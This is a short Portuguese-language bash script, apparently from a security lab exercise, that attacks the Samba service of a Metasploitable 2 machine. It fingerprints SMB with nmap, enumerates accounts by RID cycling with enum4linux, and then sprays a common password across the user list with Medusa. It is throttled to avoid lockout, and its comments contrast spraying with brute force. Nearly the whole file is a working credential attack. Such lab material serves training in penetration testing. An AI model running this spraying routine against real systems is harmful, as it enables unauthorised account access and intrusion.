#!/bin/bash
# ============================================================
# Enumeração de usuários + Password Spraying em SMB
# Alvo: Metasploitable 2 (Samba)
# ============================================================
# Uso: ./03_smb_spraying.sh <IP_DO_METASPLOITABLE>

ALVO="$1"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_METASPLOITABLE>"
  exit 1
fi

echo "[*] Etapa 1: identificando a versão do Samba..."
nmap -p 139,445 -sV "$ALVO"

echo "[*] Etapa 2: enumerando usuários via RID cycling (enum4linux)..."
enum4linux -U "$ALVO" | tee ../images/enum4linux_output.txt

echo "[*] Etapa 3: password spraying com Medusa"
echo "    (poucas senhas comuns contra vários usuários, para evitar bloqueio de conta)"
medusa -h "$ALVO" \
       -U ../wordlists/usuarios.txt \
       -p "123456" \
       -M smbnt \
       -t 2

# Diferença do password spraying para o brute force tradicional:
# - Brute force: muitas senhas contra 1 usuário (alto risco de lockout)
# - Spraying:   1 ou poucas senhas contra muitos usuários (evita lockout
#               por tentativa, mas ainda é detectável em logs/SIEM)
